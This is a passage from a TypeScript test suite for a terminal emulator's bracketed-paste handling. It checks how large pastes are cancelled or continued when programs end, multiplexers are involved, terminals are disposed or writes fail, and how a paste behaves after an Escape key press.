  session.release();
  await turns();
  session.release();
  assert.equal(await pasted, "cancelled");
  assert.equal(log.length, 65);
  assert.deepEqual(log.at(-1), ["forced", PASTE_END]);
  assert.equal(count(log.map(([, text]) => text).join(""), PASTE_START), 1);
  assert.deepEqual(getNotices(sessionId), []);
  assert.equal(session.handedBack(), 1);
});

test("the Cancel of the progress notice stops the paste", async (t) => {
  const session = bare(t);
  const { sessionId, log } = session;
  const { pasted } = await startLarge(session);
  getNotices(sessionId)[0].action?.run();
  session.release();
  await turns();
  assert.equal(await pasted, "cancelled");
  // This terminal was not bracketing, so there is no paste to end.
  assert.equal(log.length, 64);
  assert.equal(log.some(([, text]) => text.includes(ESC)), false);
});

test("a large paste into a running program stops when that program has ended", async (t) => {
  const session = bare(t);
  const { sessionId, log } = session;
  await output(t, session.terminal, `${ESC}[?2004h`);
  atPrompt(sessionId, null);
  applyPromptEvent(sessionId, { phase: "outputStart" });
  const { pasted } = await startLarge(session);

  applyPromptEvent(sessionId, { phase: "commandEnd" });
  session.release();
  await turns();
  assert.equal(await pasted, "cancelled");
  assert.equal(log.length, 64, "the rest is not typed at the shell's prompt, and no marker follows it there");
  // In place of the progress: only part of the text was pasted.
  assert.deepEqual(shown(sessionId), [
    ["paste-stopped", "warning", "The paste stopped after 256 KB of 1.5 MB: its program has ended."],
  ]);
});

test("a large paste stops when its program switches bracketed paste off, also where no shell reports anything", async (t) => {
  // The shell that takes over may switch it on again for itself before the
  // next window is due. It was never told that a paste began.
  for (const after of ["", `${ESC}[?2004h`]) {
    const session = bare(t);
    const { sessionId, log } = session;
    await output(t, session.terminal, `${ESC}[?2004h`);
    const { pasted } = await startLarge(session);

    await output(t, session.terminal, `${ESC}[?1049;2004l$ ${after}`);
    assert.equal(session.terminal.modes.bracketedPasteMode, after !== "", "the terminal obeys it as ever");
    session.release();
    await turns();
    assert.equal(log.length, 64, "the rest is not typed at the shell's prompt, and no marker follows it there");
    assert.equal(await pasted, "cancelled");
    assert.deepEqual(shown(sessionId), [
      ["paste-stopped", "warning", "The paste stopped after 256 KB of 1.5 MB: its program has ended."],
    ]);
    session.dispose();
    t.mock.timers.reset();
  }
});

test("a large paste goes on while its program redraws, and where no program was told of one", async (t) => {
  const cases = [
    // A full-screen program hides its cursor whenever it draws.
    { before: `${ESC}[?2004h`, meanwhile: `${ESC}[?25l${ESC}[2J${ESC}[?1000;1006l` },
    // Without markers the lines go to whatever reads them, and one of them may
    // start a program that has the mode on for a while.
    { before: "", meanwhile: `${ESC}[?2004h${ESC}[?2004l` },
  ];
  for (const { before, meanwhile } of cases) {
    const session = bare(t);
    const { sessionId, log } = session;
    const { parser } = session.terminal;
    const register = parser.registerCsiHandler.bind(parser);
    let watching = 0;
    parser.registerCsiHandler = (id, callback) => {
      const handler = register(id, callback);
      watching += 1;
      return {
        dispose: () => {
          watching -= 1;
          handler.dispose();
        },
      };
    };
    await output(t, session.terminal, before);
    const { pasted } = await startLarge(session);

    await output(t, session.terminal, meanwhile);
    session.release();
    await turns();
    assert.equal(log.length, 128, "the second window is on its way");

    assert.equal(stopPasteInFlight(sessionId), true);
    session.release();
    await turns();
    session.release();
    assert.equal(await pasted, "cancelled");
    assert.deepEqual(log.slice(128), before ? [["forced", PASTE_END]] : []);
    assert.deepEqual(getNotices(sessionId), []);
    assert.equal(watching, 0, "nothing goes on listening to the output");
    session.dispose();
    t.mock.timers.reset();
  }
});

test("a multiplexer is told that a large paste is over when only its pane's program has ended", async (t) => {
  // It reads the markers itself, and obeys none of its own keys meanwhile.
  const cases = [
    { known: true, before: "", after: "", told: true },
    // One the user started: it has the alternate screen, which a shell that
    // takes over from a program has not.
    { known: false, before: `${ESC}[?1049h`, after: "", told: true },
    // The multiplexer has ended as well.
    { known: true, before: `${ESC}[?1049h`, after: `${ESC}[?1049l${ESC}[?2004l`, told: false },
  ];
  for (const { known, before, after, told } of cases) {
    const session = bare(t);
    const { sessionId, log } = session;
    setSessionMultiplexed(sessionId, known);
    await output(t, session.terminal, `${before}${ESC}[?2004h`);
    atPrompt(sessionId, null);
    applyPromptEvent(sessionId, { phase: "outputStart" });
    const { pasted } = await startLarge(session);

    applyPromptEvent(sessionId, { phase: "commandEnd" });
    await output(t, session.terminal, after);
    session.release();
    await turns();
    assert.deepEqual(log.slice(64), told ? [["forced", PASTE_END]] : []);
    session.release();
    await turns();
    assert.equal(await pasted, "cancelled");
    assert.deepEqual(shown(sessionId), [
      ["paste-stopped", "warning", "The paste stopped after 256 KB of 1.5 MB: its program has ended."],
    ]);
    session.dispose();
    t.mock.timers.reset();
  }
});

test("a large paste at the prompt goes on while the shell runs what it was given", async (t) => {
  const session = bare(t);
  const { sessionId, log } = session;
  atPrompt(sessionId, null);
  const { pasted } = await startLarge(session);

  // The lines are the shell's own: commands start and end as they run.
  applyPromptEvent(sessionId, { phase: "outputStart" });
  applyPromptEvent(sessionId, { phase: "commandEnd" });
  for (let i = 0; i < 9; i++) {
    session.release();
    await turns();
  }
  assert.equal(await pasted, "sent");
  assert.equal(log.map(([, text]) => text).join(""), LARGE);
});

test("a large paste stops when its terminal is disposed", async (t) => {
  const session = bare(t);
  const { log } = session;
  await output(t, session.terminal, `${ESC}[?2004h`);
  const { pasted } = await startLarge(session);
  session.dispose();
  session.release();
  await turns();
  assert.equal(await pasted, "cancelled");
  // Nothing more is written to a session that is going away, the end of the
  // paste included.
  assert.equal(log.length, 64);
  assert.equal(log.some(([, body]) => body.includes(PASTE_END)), false);
  assert.equal(session.handedBack(), 0, "there is no terminal to hand the keyboard to");
});

test("a write that fails ends the paste without an unhandled error", async (t) => {
  t.mock.timers.enable({ apis: ["setTimeout", "Date"], now: 9_000_000 });
  const sessionId = "paste-failing-write";
  const terminal = new Terminal({ allowProposedApi: true });
  const lane = createInputLane(sessionId, {
    user: () => undefined,
    send: () => Promise.reject(new Error("session closed")),
  });
  const disposables: Array<{ dispose(): void }> = [lane];
  installFeatures({ sessionId, terminal, lane, onDispose: (d) => disposables.push(d) });
  t.after(() => {
    for (const disposable of disposables) disposable.dispose();
    terminal.dispose();
  });
  assert.equal(await pasteText(sessionId, "x".repeat(10_000), { source: "api" }), "rejected");
});

// ------------------------------------------------------------ behind an Escape

test("behind an Escape that still hangs a paste asks first, and waits where that ends by itself", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  // Nothing else keeps the process while a paste waits.
  const alive = setInterval(() => undefined, 1000);
  t.after(() => clearInterval(alive));
  const lane = getInputLane(sessionId);
  assert.ok(lane);
  await output(t, terminal, `${ESC}[?2004h`);
  atPrompt(sessionId, true);
  // Nothing is bound to the key, or the shell does not say.
  for (const can of [null, parseCan("I;v=1;s=zsh;c=0;esc=0;two=0;l=1")]) {
    noteShellCan(sessionId, can);
    lane.user(ESC);
    const pasted = pasteTerminalText(sessionId, "one\ntwo");
    await turns();
    assert.equal(question(sessionId).receiver, "lines");
    sayNo(sessionId);
    assert.equal(await pasted, false);
    lane.user("x");
  }
  // In vi mode it does something by itself, and what comes later is another key.
  noteShellCan(sessionId, parseCan("I;v=1;s=zsh;c=0;esc=10;two=0;l=1"));
  t.after(() => noteShellCan(sessionId, null));
  lane.user(ESC);
  const from = performance.now();
  assert.equal(await pasteTerminalText(sessionId, "one\ntwo"), true);
  assert.ok(performance.now() - from >= 100);
  assert.ok(forced(log).endsWith(PASTE_END));
  // A program has its own way with keys.
  noteShellCan(sessionId, null);
  applyPromptEvent(sessionId, { phase: "outputStart" });
  lane.user(ESC);
  assert.equal(await pasteTerminalText(sessionId, "one\ntwo"), true);
});
